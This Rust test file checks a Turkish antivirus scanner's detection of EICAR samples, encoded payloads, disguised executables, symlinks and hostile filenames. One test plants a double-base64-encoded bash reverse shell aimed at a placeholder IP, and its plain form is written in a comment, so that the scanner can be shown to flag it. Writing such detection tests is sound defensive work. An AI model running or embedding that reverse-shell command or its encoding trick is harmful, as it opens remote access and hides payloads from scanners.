//! Derlenmiş programı uçtan uca sınar. Örnekler zararsızdır ve test sırasında üretilir.

use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};
use std::process::Command;

struct Dir(PathBuf);

impl Dir {
    fn new(name: &str) -> Self {
        // /tmp konum puanı eklediği için hedef klasör kullanılır.
        let path = Path::new(env!("CARGO_TARGET_TMPDIR")).join(name);
        let _ = fs::remove_dir_all(&path);
        fs::create_dir_all(&path).unwrap();
        Dir(path)
    }

    fn file(&self, name: &str, data: impl AsRef<[u8]>) -> PathBuf {
        let path = self.0.join(name);
        fs::write(&path, data).unwrap();
        path
    }
}

fn run(args: &[&str], path: &Path) -> (i32, String) {
    let out = Command::new(env!("CARGO_BIN_EXE_antilirus")).args(args).arg(path).output().unwrap();
    (out.status.code().unwrap(), String::from_utf8(out.stdout).unwrap())
}

fn eicar() -> String {
    ["X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD", "-ANTIVIRUS-TEST-FILE!$H+H*"].concat()
}

#[test]
fn eicar_is_detected_only_as_specified() {
    let d = Dir::new("eicar");
    d.file("virus.com", eicar());
    d.file("satir.com", eicar() + "\r\n");
    d.file("not.txt", format!("EICAR metni şudur: {}", eicar()));
    let (code, out) = run(&["tara"], &d.0);
    assert_eq!(code, 1);
    assert_eq!(out.matches("[ZARARLI]").count(), 2, "{out}");
    assert!(!out.contains("not.txt"));
}

#[test]
fn clean_folder_and_missing_path() {
    let d = Dir::new("temiz");
    d.file("a.sh", "#!/bin/sh\necho merhaba\n");
    d.file("bos", "");
    assert_eq!(run(&["tara"], &d.0).0, 0);
    assert_eq!(run(&["tara"], &d.0.join("yok")).0, 2);
}

#[test]
fn nested_encoding_is_opened() {
    let d = Dir::new("gizli");
    // İki kat base64: "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"
    d.file(
        "kur.sh",
        "#!/bin/sh\nX=WW1GemFDQXRhU0ErSmlBdlpHVjJMM1JqY0M4eU1ETXVNQzR4TVRNdU5TODBORFEwSURBK0pqRT0=\necho $X\n",
    );
    let (code, out) = run(&["tara"], &d.0);
    assert_eq!(code, 1, "{out}");
    assert!(out.contains("Betik.TersKabuk.Bash"), "{out}");
}

#[test]
fn hash_list_and_json() {
    let d = Dir::new("ozet");
    let list = d.file("liste.txt", "# test\nBA7816BF8F01CFEA414140DE5DAE2223B00361A396177A9CB410FF61F20015AD Ornek.Zararli\n");
    d.file("tuhaf \"ad\"\n.bin", "abc");
    let (code, out) = run(&["tara", "--json", "--ozetler", list.to_str().unwrap()], &d.0);
    assert_eq!(code, 1);
    assert!(out.contains("Ornek.Zararli") && out.contains(r#"tuhaf \"ad\"\u000a.bin"#), "{out}");
    assert_eq!(out.lines().count(), 1);
}

#[test]
fn links_are_not_followed_and_names_are_sanitised() {
    let outside = Dir::new("bag-disi");
    outside.file("v.com", eicar());
    let d = Dir::new("bag");
    symlink(&outside.0, d.0.join("klasor")).unwrap();
    symlink(outside.0.join("v.com"), d.0.join("dosya")).unwrap();
    symlink(&d.0, d.0.join("dongu")).unwrap();
    assert_eq!(run(&["tara"], &d.0).0, 0);

    let first = d.file("\x1b[2Jkotu.com", eicar());
    fs::hard_link(&first, d.0.join("ikinci")).unwrap();
    let (_, out) = run(&["tara"], &d.0);
    assert!(!out.contains('\x1b'));
    assert_eq!(out.matches("[ZARARLI]").count(), 2, "dosyanın her adı yazılmalı: {out}");
}

#[test]
fn exclusion_and_disguised_program() {
    let d = Dir::new("haric");
    let own = fs::read(env!("CARGO_BIN_EXE_antilirus")).unwrap();
    let photo = d.file("tatil.jpg", own);
    fs::set_permissions(&photo, fs::Permissions::from_mode(0o644)).unwrap();
    let (code, out) = run(&["tara"], &d.0);
    assert_eq!(code, 1);
    assert!(out.contains("Konum.SahteUzanti"), "{out}");
    assert_eq!(run(&["tara", "--haric", photo.to_str().unwrap()], &d.0).0, 0);
}

#[test]
fn scanner_does_not_flag_itself() {
    let (code, out) = run(&["tara"], Path::new(env!("CARGO_BIN_EXE_antilirus")));
    assert_eq!(code, 0, "{out}");
}
